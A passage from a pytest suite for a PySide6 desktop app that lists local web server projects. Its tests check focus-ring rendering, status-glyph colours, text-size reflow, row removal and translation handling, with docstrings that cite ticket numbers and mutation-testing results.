    with qtbot.waitActive(window):
        window.activateWindow()
    row = rows_of(window)[0]

    # Qt hands focus to the first focusable widget when the window is shown, so
    # the row already has it here. Without this the baseline grab is a *focused*
    # render, both images match, and the test reports "no ring" whether or not
    # one is painted.
    row.clearFocus()
    assert not row.hasFocus(), "the baseline must be an unfocused render"
    unfocused = row.grab().toImage()

    focus_by_keyboard(qtbot, row)
    assert row.hasFocus(), "the fixture must actually focus the row"
    focused = row.grab().toImage()

    difference = changed_pixels(unfocused, focused)
    assert difference > 0, (
        "focused and unfocused render identically — the focus ring is invisible"
    )
    # A handful of changed pixels would be an antialiasing artefact, not a ring.
    # The ring's own perimeter is roughly 2 * (w + h) * pen width.
    perimeter = 2 * (row.width() + row.height())
    assert difference > perimeter, (
        f"only {difference} pixels changed against a {perimeter}px perimeter — "
        f"too few to be a ring around the row"
    )


def test_a_row_focused_by_the_mouse_paints_no_ring(qtbot, built) -> None:
    """The ring is for the keyboard; a click focuses the row and draws nothing.

    The user's call (LWSM-1425): someone using the mouse can see what they
    clicked. Every Fusion control already behaved this way, so before this the
    row was the one thing that drew a ring on a click.

    A real click, not `setFocus(MouseFocusReason)`: Qt clears the window's
    `WA_KeyboardFocusChange` on the mouse press itself, and that is the signal
    the row reads.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    row = rows_of(window)[0]
    row.clearFocus()
    unfocused = row.grab().toImage()

    # Keyboard focus first, ring on screen: the click below must take it away
    # from a row that already has focus, where focus itself does not move.
    focus_by_keyboard(qtbot, row)
    assert changed_pixels(unfocused, row.grab().toImage()) > 0, (
        "a row focused by Tab paints no ring"
    )

    # The glyph column belongs to the row itself, not to a child control.
    qtbot.mouseClick(
        row,
        Qt.MouseButton.LeftButton,
        pos=QPoint(row._glyph_x + row._glyph_width // 2, row.height() // 2),
    )
    assert row.hasFocus(), "the click must actually focus the row"

    assert changed_pixels(unfocused, row.grab().toImage()) == 0, (
        "a row focused by a mouse click paints a focus ring"
    )


def test_a_status_change_requests_a_repaint(qtbot, built, monkeypatch) -> None:
    """The glyph is painted, so `update_from` has to mark the row dirty itself.

    **This asserts the call, not the pixels, and that is a deliberate retreat.**
    § 4.4 flags `self.update()` as a hazard because `grab()` repaints
    unconditionally, so no render-based test can see a missing repaint request
    (LWSM-1109). Trying anyway: a `paintEvent` counter stayed green with
    `self.update()` deleted, because the three labels change text on the same
    tick and the row is repainted regardless. In P02 there is no observable
    difference at all, so the mechanism is the only surface left — and a test
    that goes red on the mutation beats one that cannot.

    It stops being redundant at LWSM-1011, whose seven states allow a status to
    change while the word rendered for it does not: then nothing else dirties
    the row and only this call repaints the glyph.
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    row = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()

    calls: list[int] = []
    real_update = row.update

    def spy(*args, **kwargs) -> None:
        calls.append(1)
        real_update(*args, **kwargs)

    # On the instance: `ProjectRow` is a Python class, so `self.update()`
    # resolves to this before QWidget.update.
    row.update = spy

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert calls, (
        "a status change did not request a repaint — at LWSM-1011 the painted "
        "glyph would keep its old colour until something else dirtied the row"
    )


def test_the_focus_ring_is_painted_in_the_accent_token(qtbot, built) -> None:
    """INV-17's two halves never met, so the ring's COLOUR was owned by nothing.

    One test asserts a contrast property of the `accent` *token*; the other
    asserts only that the focused and unfocused renders differ. Neither
    observes which colour the widget paints — so painting the ring in the
    *state* token left the whole suite green, and a palette whose state token
    sat at 2:1 would have shipped an invisible ring with INV-17 reporting
    green (LWSM-1105).

    QPainter antialiasing is off by default, so the ring's straight edges are
    the pen colour exactly and no tolerance is needed.
    """
    from PySide6.QtGui import QColor

    theme = Theme.default()
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    row = rows_of(window)[0]

    focus_by_keyboard(qtbot, row)
    assert row.hasFocus(), "the fixture must actually focus the row"
    focused = row.grab().toImage()

    # The middle of the top edge: ring, never text, on every row width.
    painted = QColor(focused.pixel(row.width() // 2, 0))

    assert painted == theme.focus_ring_color(), (
        f"the ring is painted {painted.name()}, not the accent token "
        f"{theme.focus_ring_color().name()}"
    )
    # Named explicitly, because the state token is what a plausible edit would
    # reach for and it is the mutation that left every test green.
    assert painted != theme.state_color(ProjectStatus.RUNNING), (
        "the ring is painted in the state token"
    )


def glyph_column_pixels(row, glyph: str = "●") -> list[int]:
    """The glyph column's pixels, with the glyph text forced to a constant.

    Two statuses paint different *shapes* as well as different colours, so
    comparing them directly proves nothing about colour — the same reasoning
    as `render_with_common_text` one level out. Forcing one glyph leaves the
    state token as the only thing that can still differ.
    """
    row._glyph_text = glyph
    row.update()
    image = row.grab().toImage()
    return [
        image.pixel(x, y)
        for y in range(image.height())
        for x in range(row._glyph_x, row._glyph_x + row._glyph_width)
    ]


def test_the_painted_glyph_takes_the_matching_state_token(qtbot, built) -> None:
    """§ 4.4 requires the glyph to take "the matching state token's colour",
    and colour is one of `design-accessibility.md § Accessibility`'s three
    redundant signals.

    Nothing checked it: INV-19 checks the glyph is *drawn* and INV-23 checks
    only the *word*, so painting every glyph in the `stopped` token regardless
    of state left the whole suite green (LWSM-1105).

    One row driven through two statuses by the real poll path, so the geometry,
    the font and the glyph text are all identical and the colour is the only
    remaining variable.
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    assert row._view.status is ProjectStatus.RUNNING
    running = glyph_column_pixels(row)

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    assert row._view.status is ProjectStatus.STOPPED
    stopped = glyph_column_pixels(row)

    assert running != stopped, (
        "the glyph renders identically for running and stopped with the same "
        "glyph text — it is not taking the state token's colour"
    )


def test_the_focus_ring_grows_with_the_text(qtbot, built) -> None:
    """`§ O7`: sizes come from the text metric. A pixel constant would thin the
    ring to a hairline at LWSM-1032's 200 % text setting."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    small = row.focus_ring_width()

    font = row.font()
    font.setPointSizeF(font.pointSizeF() * 2)
    row.setFont(font)

    assert row.focus_ring_width() > small


def test_an_application_font_change_reflows_an_existing_row(qtbot, built) -> None:
    """INV-25 — `§ O8` clause 4's 200 % path, by the route a real control uses.

    `_apply_text_metrics`'s docstring says it is re-applied on every font change
    "so LWSM-1032's 100-200 % text-size control does not leave these stale". It
    was not: measured on 2026-08-07, `QApplication.setFont()` and
    `MainWindow.setFont()` each produced **zero** calls to it and left the row's
    metrics unchanged, because `setStyleSheet` makes QStyleSheetStyle resolve a
    font onto every descendant — which marks it explicitly set, so neither the
    `FontChange` event nor the new value propagates. Isolated against a bare
    `QWidget` tree: 1 `FontChange` without a style sheet, 0 with one.

    Only `row.setFont()` worked, and all three tests covering the 200 % path
    used exactly that — so the suite reported the path as covered while the
    route a text-size control actually takes was dead. This test drives the
    **application** font for that reason; driving the row's would restore the
    same blind spot.
    """
    from PySide6.QtWidgets import QApplication

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    before = (row._glyph_width, row.layout().contentsMargins().left())

    bigger = QApplication.font()
    bigger.setPointSizeF(bigger.pointSizeF() * 2)
    QApplication.setFont(bigger)
    qtbot.wait(1)

    after = (row._glyph_width, row.layout().contentsMargins().left())
    assert after != before, (
        f"the row's metrics are unchanged at {before} after the application "
        f"font doubled — the reflow never reached it"
    )
    assert row._glyph_width > before[0], (
        f"the glyph column shrank or held at {after[0]} from {before[0]}"
    )


# --- INV-13: rows are updated, not rebuilt ------------------------------------


def test_focus_survives_a_status_change(qtbot, built) -> None:
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    row = rows_of(window)[0]
    row.setFocus()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    # Identity, not equality: a rebuilt layout would give a new widget and drop
    # focus mid-read for a magnifier user.
    assert rows_of(window)[0] is row
    assert row._state.text() == "stopped"


def test_keyboard_focus_is_still_held_after_a_status_change(qtbot, built) -> None:
    """INV-13's own words: the widget that had keyboard focus still has it
    (LWSM-1398). The test above checks the row is the same widget, in a window
    never shown, where nothing can hold focus at all."""
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    row = rows_of(window)[0]
    row.setFocus()
    assert row.hasFocus(), "the fixture must actually focus the row"

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert row._state.text() == "stopped", "the status must actually change"
    assert row.hasFocus(), "a status change took keyboard focus off the row"
    assert window.focusWidget() is row


# --- INV-7: the row follows a real socket, within 2 seconds -------------------


@pytest.mark.integration
def test_row_follows_a_real_socket(qtbot, built) -> None:
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.listen(1)
    try:
        controller = ProjectController([record("a", port)], PortProbe())
        built.append(controller)
        window = MainWindow(controller, Theme.default(), [])
        qtbot.addWidget(window)
        controller.start_polling()

        row = None
        qtbot.waitUntil(lambda: bool(rows_of(window)), timeout=2000)
        row = rows_of(window)[0]
        qtbot.waitUntil(lambda: row._state.text() == "running", timeout=2000)

        sock.close()
        qtbot.waitUntil(lambda: row._state.text() == "stopped", timeout=2000)
    finally:
        sock.close()


# --- INV-15: a RegistryError opens an empty window, it does not raise ---------


def test_registry_error_opens_an_empty_window(qtbot, built, tmp_path) -> None:
    # build_window rather than main: main blocks in app.exec(), so a test that
    # called it would never return. A file that cannot be parsed, not a missing
    # one: since LWSM-1008 a missing file is the first run, which is not an
    # error and shows none.
    projects = tmp_path / "projects.json"
    projects.write_text("{ not json", encoding="utf-8")
    window, controller = build_window(projects)
    built.append(controller)
    qtbot.addWidget(window)

    assert rows_of(window) == []
    message = message_of(window)
    assert "projects.json" in message, message
    # INV-15 promises the file AND the reason (LWSM-1398).
    assert "not valid JSON" in message, message


def test_a_dense_malformed_file_does_not_flood_the_log_before_the_window(
    qtbot, built, dense_malformed_file, caplog
) -> None:
    """The delivery half of LWSM-1115: the cap must reach `build_window`.

    `build_window` emits one `log.warning` per reason and runs *before*
    `window.show()`, so an unbounded list is not merely a large log — it is that
    many seconds of no window, with nothing on screen to interrupt. Measured at
    the file-size cap before the fix: 524,271 records, 28.7 MB, 8.7 s.

    Asserting the record count as well as the clock, because the count is
    deterministic and the clock is not: a loaded machine can make any wall-time
    bound flaky, so the time here is a smoke bound on the order of magnitude
    (seconds, not tens of seconds) and the count is the real assertion.
    """
    import logging
    import time

    with caplog.at_level(logging.WARNING, logger="lwsm"):
        start = time.perf_counter()
        window, controller = build_window(dense_malformed_file)
        elapsed = time.perf_counter() - start
    built.append(controller)
    qtbot.addWidget(window)

    notices = [r for r in caplog.records if "project list:" in r.getMessage()]
    assert len(notices) <= 101, f"{len(notices):,} log records for one bad file"
    assert elapsed < 5.0, f"build_window took {elapsed:.1f} s before showing a window"


def test_notices_reach_the_status_bar(qtbot, built, tmp_path) -> None:
    import json

    path = tmp_path / "projects.json"
    path.write_text(
        json.dumps(
            {
                "schema_version": 1,
                "projects": [
                    {"path": "relative", "name": "bad-one"},
                    {"path": "also-relative", "name": "bad-two"},
                    {"path": "/srv/ok", "name": "ok", "port": 5005},
                ],
            }
        ),
        encoding="utf-8",
    )
    window, controller = build_window(path)
    built.append(controller)
    qtbot.addWidget(window)

    message = message_of(window)
    assert "bad-one" in message, message
    assert "(+1 more)" in message, message
    assert len(rows_of(window)) == 1, "the good record still renders"


# --- LWSM-1082: the low-severity tail ------------------------------------------


class ShrinkingController:
    """Stands in for LWSM-1008's rescan: the record list can lose an entry."""

    def __init__(
        self, controller: ProjectController, keep_from: int | None = None
    ) -> None:
        """`drop` removes every row, or every row before `keep_from`."""
        self._controller = controller
        self.drop = False
        self._keep_from = keep_from

    def rows(self):
        rows = self._controller.rows()
        if not self.drop:
            return rows
        return [] if self._keep_from is None else rows[self._keep_from :]

    def __getattr__(self, item):
        return getattr(self._controller, item)


def test_a_removed_project_loses_its_row(qtbot, built) -> None:
    """`_sync_rows` only ever added. A project dropped from the list lingered
    showing its last observed state, which `§ O5` forbids.

    Asserts the widget is gone from the SCREEN, not from `_rows`. Reading the
    dict is satisfied by the `pop()` alone: deleting both `removeWidget` and
    `deleteLater` left the previous shape of this test green (LWSM-1106).
    """
    controller = build_controller(built, [record("a", 5005)], FakeProbe(5005))
    shrinking = ShrinkingController(controller)
    window = MainWindow(shrinking, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    assert len(rows_of(window)) == 1
    widget = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()

    shrinking.drop = True
    window._sync_rows()

    assert rows_of(window) == [], "the row outlived the project"
    # `QLayout.removeWidget` neither hides nor reparents, and `deleteLater`
    # only lands on a DeferredDelete pass — so the widget was still visible,
    # still parented and still occupying its rectangle after processEvents().
    assert not widget.isVisible(), "the removed row is still on screen"
    assert widget.parent() is None, "the removed row is still in the window"


def test_a_removed_row_does_not_overlap_the_row_that_replaces_it(qtbot, built) -> None:
    """The surviving row moves up INTO the removed row's rectangle.

    Verified with two rows, dropping the first: the removed row stayed at
    `QRect(9, 9, 182, 37)` and the survivor moved into it, so the two
    geometries intersected. Sub-frame in production because the loop spins
    before the next paint — but that is an undocumented dependence on Qt's
    delete ordering, and one `setParent(None)` removes it (LWSM-1106).
    """
    controller = build_controller(
        built, [record("a", 5005), record("b", 5006)], FakeProbe(5005)
    )
    # Drops the FIRST row, so the survivor moves up into its rectangle.
    shrinking = ShrinkingController(controller, keep_from=1)
    window = MainWindow(shrinking, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    assert len(rows_of(window)) == 2
    removed = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()
    vacated = removed.geometry()

    shrinking.drop = True
    window._sync_rows()
    # `activate()` rather than a loop spin: the re-layout has to have happened
    # for the survivor to have moved, but spinning would run the
    # DeferredDelete pass and destroy the very widget under test.
    window._rows_layout.activate()
    survivor = rows_of(window)[0]

    # The precondition, asserted rather than assumed: the survivor really does
    # move into the space the removed row held, so a row left visible and
    # parented is drawn on top of it. Without this, the two assertions below
    # could pass in a layout where nothing ever moved.
    assert survivor.geometry().intersects(vacated), (
        f"the survivor at {survivor.geometry()} did not move into the vacated "
        f"{vacated} — this test is no longer exercising the overlap"
    )
    # Not a rect comparison: once unparented, the removed widget keeps its old
    # rectangle in its own coordinate space, so comparing the two says nothing.
    # Hidden and unparented is what makes it undrawable in this window.
    assert not removed.isVisible(), "the removed row is still on screen"
    assert removed.parent() is None, "the removed row is still in the window"


def test_an_unmapped_state_does_not_crash_the_row(qtbot, built) -> None:
    """`STATE_GLYPHS[...]` and the theme's token map both ran inside a signal
    handler, so a state added by LWSM-1011 would be a UI crash rather than a
    missing glyph."""
    from enum import StrEnum

    from lwsm.controller import RowView

    class FutureStatus(StrEnum):
        # ADR-0004's seven states; LWSM-1011 splits the collapsed `running` into
        # these. A separate enum rather than a bare string, so the row is handed
        # the same shape a real new member would have.
        FOREIGN = "running (foreign)"

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]

    invented = RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=FutureStatus.FOREIGN,
    )
    row.update_from(invented)

    # The word still carries the state, which is the signal that must survive.
    assert row._state.text() == "running (foreign)"


def test_the_row_resizes_its_cells_when_the_font_grows(qtbot, built) -> None:
    """Computed once, the minimum widths would go stale under LWSM-1032's
    100-200 % text-size control."""
    # No port, so the cell reads "no port", the floor's own text: a longer
    # cell widens the shared column past the floor, and the comparison below
    # would then measure the column rather than the floor (LWSM-1038).
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    row = rows_of(window)[0]
    state_before = row._state.minimumWidth()
    # The port cell too: `_port.setMinimumWidth` could be deleted outright and
    # the suite stayed green, because only the state cell was asserted
    # (LWSM-1109).
    port_before = row._port.minimumWidth()

    font = row.font()
    font.setPointSizeF(font.pointSizeF() * 2)
    row.setFont(font)

    assert row._state.minimumWidth() > state_before
    assert row._port.minimumWidth() > port_before


def glyph_ink_bounds(row) -> tuple[int, int]:
    """The leftmost and rightmost columns the glyph actually paints.

    Blank the glyph and re-render: the difference IS the glyph, which is the
    same trick `test_the_glyph_is_still_painted_after_leaving_the_label` uses
    and for the same reason — '○' and '?' are antialiased strokes, so no pixel
    in them equals the pure token colour.

    Scanned across the **whole row**, never across the reserved column: a
    count scoped to the column cannot see that the column is the problem.
    """
    with_glyph = row.grab().toImage()
    kept, row._glyph_text = row._glyph_text, ""
    without_glyph = row.grab().toImage()
    row._glyph_text = kept

    columns = [
        x
        for y in range(with_glyph.height())
        for x in range(with_glyph.width())
        if with_glyph.pixel(x, y) != without_glyph.pixel(x, y)
    ]
    assert columns, "the glyph painted nothing at all"
    return min(columns), max(columns)


def test_the_glyph_is_not_clipped_when_the_text_size_doubles(qtbot, built) -> None:
    """`coding-overrides.md § O8` clause 4: reflows at 200 % text size without clipping.

    `_glyph_width` and the widened left content margin were computed once in
    `__init__`, and `changeEvent`'s `FontChange` branch recomputed only the
    state and port minimum widths — while `_apply_text_metrics`'s own
    docstring claimed it kept sizes fresh. `paintEvent` draws into
    `QRect(self._glyph_x, 0, self._glyph_width, ...)` and `drawText` **clips**
    to that rectangle.

    Measured before the fix: 13 px reserved against 14 px needed at 200 % and
    22 px at 300 %, with the ink running to both edges of the reserved
    rectangle at both scales (unclipped at 100 %, ink [14, 20] inside a
    [11, 24) column). This is the setting the people who need the glyph will
    be using.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    shown(qtbot, window)

    font = row.font()
    font.setPointSizeF(font.pointSizeF() * 2)
    row.setFont(font)

    left, right = glyph_ink_bounds(row)
    last_column = row._glyph_x + row._glyph_width - 1

    # Strictly inside, not merely overlapping: clipped ink runs to the
    # rectangle's own edges, which is precisely what 200 % produced.
    assert row._glyph_x < left <= right < last_column, (
        f"the glyph paints columns [{left}, {right}] in a reserved column of "
        f"[{row._glyph_x}, {last_column}] — it is being clipped at 200 % text"
    )


# --- LWSM-1081: the strings are reachable by a translator ----------------------


def test_the_title_bar_carries_the_version(qtbot, built) -> None:
    """LWSM-1186: the title names the running version.

    Asserted against `__version__` rather than against a literal. The first
    release bumps that constant, and a test pinned to `0.0.0` would redden CI
    on the release commit rather than on a defect.

    This test deliberately does NOT send `LanguageChange` and assert the title
    again. It was drafted that way, and the mutation run showed that assertion
    was vacuous: with no translator installed a retranslate rebuilds the same
    string, so it held whether or not `changeEvent` touched the title at all —
    deleting that `setWindowTitle` left it green. What pins the version across
    a retranslate is `test_a_translator_installed_later_reaches_an_existing_row`,
    whose uppercasing translator makes the two titles differ; that mutant dies
    there.
    """
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    assert window.windowTitle() == f"Local Web Server Manager {__version__}"


def test_every_visible_string_goes_through_a_translator(qtbot, built) -> None:
    """`grep` for `.tr(` and `QCoreApplication.translate` across src/ returned
    zero hits, against `~/.claude/standards/languages/qt.md` § Idioms.

    Asserted by installing a translator and reading the rendered text, not by
    grepping for the call — a wrapper that is never consulted looks identical
    to one that is.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
        row = rows_of(window)[0]

        assert row._state.text() == "UNKNOWN"
        assert row._port.text() == "NO PORT"
        assert window.windowTitle() == f"LOCAL WEB SERVER MANAGER {__version__}"

        with_port, _ = window_for(qtbot, built, [record("b", 5005)], FakeProbe(5005))
        # The number is interpolated into the translated string, not appended
        # to it — a translator must be able to move it.
        assert rows_of(with_port)[0]._port.text() == "PORT 5005\n(CONFIRMED)"
    finally:
        app.removeTranslator(translator)


def test_the_untranslated_words_are_unchanged(qtbot, built) -> None:
    """With no translator installed the source strings render as before, so
    INV-6's announcement and every existing assertion still hold."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    assert (
        rows_of(window)[0].accessibleName() == "running, port 5005 (confirmed), named a"
    )


def test_a_translator_installed_later_reaches_an_existing_row(qtbot, built) -> None:
    """§ 4.4's stated reason for translating at call time was untrue as written.

    There was no `LanguageChange` branch, and LWSM-1076's equality guard
    suppresses the only path that would re-render — so a row built *before* the
    translator rendered untranslated forever while one built after rendered
    translated. Every existing translator test installs first and so cannot see
    it (LWSM-1107).
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    from PySide6.QtCore import QEvent
    from PySide6.QtWidgets import QApplication

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    assert row._state.text() == "running", "precondition: built untranslated"

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        # The event is delivered by hand, and that is a real limit on what this
        # test proves. Measured against the pinned PySide6 6.11.1: with the
        # event loop running and the window the only registered top-level
        # widget, `installTranslator` returned True and Qt still did **not**
        # post `LanguageChange` to it — while a bare `QMainWindow` in the same
        # shape did receive it. So this pins the handler, which is the half
        # this project owns; it does not pin Qt's broadcast.
        #
        # No user-visible impact in P02, which has no language switcher. A
        # switcher (LWSM-1032's neighbourhood) installs the translator itself
        # and can send this same event, so the mechanism is what it needs.
        QApplication.sendEvent(window, QEvent(QEvent.Type.LanguageChange))

        assert row._state.text() == "RUNNING", (
            "a row built before the translator was installed never retranslated"
        )
        assert row._port.text() == "PORT 5005\n(CONFIRMED)"
        assert "HIGH CONTRAST (DARK)" in theme_entries(window)
        assert window.windowTitle() == f"LOCAL WEB SERVER MANAGER {__version__}"
        # The announcement must follow the words a listener actually hears.
        assert row.accessibleName() == "RUNNING, PORT 5005 (CONFIRMED), NAMED a"
    finally:
        app.removeTranslator(translator)


def test_the_status_bar_summary_is_translatable(qtbot, built) -> None:
    """`f" (+{len(notices) - 1} more)"` was built with an f-string and never
    reached a translator, so the banner read the same in every language —
    against § 4.4's "**every** user-visible string in this file" (LWSM-1107).
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window = MainWindow(
            build_controller(built, [record("a", 5005)], FakeProbe(5005)),
            Theme.default(),
            ["first notice", "second notice", "third notice"],
        )
        qtbot.addWidget(window)
        assert "MORE" in message_of(window), message_of(window)
    finally:
        app.removeTranslator(translator)


def test_a_translator_can_reorder_the_notice_count(qtbot, built) -> None:
    """LWSM-1531 point 1. The count was a fragment glued after the first
    notice, so a translation could not put it first or inflect it. One template
    holds both, so the translator owns the whole sentence. Dies on going back
    to a fragment, which this translator never sees."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Reorder(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return "<%2 more> %1" if sourceText == "%1 (+%2 more)" else ""

        def isEmpty(self) -> bool:
            return False

    translator = Reorder()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window = MainWindow(
            build_controller(built, [record("a", 5005)], FakeProbe(5005)),
            Theme.default(),
            ["first notice", "second notice", "third notice"],
        )
        qtbot.addWidget(window)
        assert message_of(window) == "<2 more> first notice", message_of(window)
    finally:
        app.removeTranslator(translator)


def test_a_translation_that_widens_a_column_also_widens_the_floor(
    qtbot, built, big_screen
) -> None:
    """The other arm of LWSM-1200, and a mutant proved it unmeasured.

    Deleting the re-floor from the `FontChange` branch reddened the suite;
    deleting it from `LanguageChange` did not, though the reason the floor has
    to follow is the same — a translated button label is a wider column, and
    `apply_column_widths` then makes that width fixed.

    The event is sent by hand rather than by installing a translator and
    waiting: `installTranslator` only broadcasts once the event loop is
    running, and `CLAUDE.md` records that even then Qt did not post it to
    `MainWindow`. So this proves the window's own handling, which is what the
    mutant was about.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Padding(QTranslator):
        """Every string comes back longer, the way a real language can."""

        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText + "MMMMMMMM"

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    before = window.minimumWidth()

    translator = Padding()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window.changeEvent(QEvent(QEvent.Type.LanguageChange))
        # The floor is deferred to a zero-timer, because the layout's size
        # hint is not recomputed until its posted LayoutRequest is delivered.
        qtbot.waitUntil(lambda: window.minimumWidth() > before, timeout=2000)

        assert window.minimumWidth() > before, (
            f"the columns grew for the translation and the floor stayed at "
            f"{before} px, so the window can still be dragged narrower than "
            "its own content"
        )
    finally:
        app.removeTranslator(translator)


def test_every_translated_string_uses_one_context(qtbot, built) -> None:
    """§ 4.4: one context for the whole file, so a translator has one place to
    look. `self.tr("Local Web Server Manager")` resolved under `"MainWindow"`,
    not the `_TR_CONTEXT = "ProjectRow"` the file declares (LWSM-1107)."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    seen: list[str] = []

    class Recording(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            seen.append(context)
            return sourceText

    translator = Recording()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    finally:
        app.removeTranslator(translator)

    assert seen, "no string was routed through a translator at all"
    # The literal, not a constant: LWSM-1304 removed `_TR_CONTEXT` because
    # lupdate cannot see through it. This test is now what holds the rule.
    # "Core" is the core modules' own sentences and labels, drawn by `shown()`
    # (LWSM-1478); the high-contrast themes' labels are the ones built here.
    assert set(seen) == {"ProjectRow", "Core"}, sorted(set(seen))


def test_a_broken_translation_loses_the_number_not_the_window(qtbot, built) -> None:
    """A translation is data from outside the program.

    One that drops the placeholder must not take the row down — with
    `str.format` it raised KeyError inside a signal handler, which is
    LWSM-1082's crash class arriving by a new route.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Broken(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return "{port} %2 porta"  # every placeholder wrong

    translator = Broken()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
        assert rows_of(window)[0]._port.text() == "{port} %2 porta\n{port} %2 porta"
    finally:
        app.removeTranslator(translator)


def test_a_broken_translation_of_a_save_failure_is_shown_not_raised(
    qtbot, built, app_font
) -> None:
    """The two save-failure messages sit inside `except` blocks whose whole job
    is to keep an unwritable settings file from taking the window down.

    Written with `str.format`, a translation that renamed the placeholder raised
    `KeyError` back out of the handler, so the handled failure became LWSM-1082's
    crash by another route (LWSM-1176). `str.replace` cannot raise whatever comes
    back, and the test asserts the message rather than the absence of an
    exception: PySide6 swallows one raised in a slot it invoked, so a `trigger()`
    that died silently leaves the banner empty instead.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    broken = "Impossible : {raison}"  # every placeholder renamed

    class Broken(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return broken

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    translator = Broken()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window, _ = scaled_window(
            qtbot, built, save_text_scale=refuse, save_theme=refuse
        )

        window._text_size_actions[200].trigger()
        assert message_of(window) == broken

        window.set_status_message("")
        window.set_theme("emerald")
        assert message_of(window) == broken
    finally:
        app.removeTranslator(translator)


# --- LWSM-1113: the palette is applied, not merely built ----------------------


def test_the_window_carries_the_theme_palette(qtbot, built) -> None:
    """`to_palette()` has to reach a widget, and nothing checked that it did.

    `tests/test_theme.py::test_every_palette_role_carries_its_token` asserts the
    returned `QPalette` **object** — so deleting
    `self.setPalette(theme.to_palette())` from `MainWindow.__init__` left all
    150 tests green, twice over (LWSM-1113). The palette was built correctly and
    thrown away, and the only test that could have noticed was looking at the
    wrong end of the call.

    Scope is the window's own palette. It used to carry a note here saying the
    theme "does not in fact reach the window's descendants" — true when it was
    written and **false since LWSM-1118**, which is why it is rewritten rather
    than left standing: a comment stating a fixed defect as current fact is the
    LWSM-1108 class of error, and this project has already had to clear one
    round of those.

    The window now inherits the palette from the application rather than having
    it set directly, so this and
    `test_the_theme_reaches_the_cells_not_only_the_window` redden on the same
    mutation. They are still separate: this one fails if the theme reaches
    nothing at all, that one fails if it reaches the frame and stops there —
    which is exactly the state that survived three reviews.
    """
    from PySide6.QtGui import QColor, QPalette

    theme = Theme.default()
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))

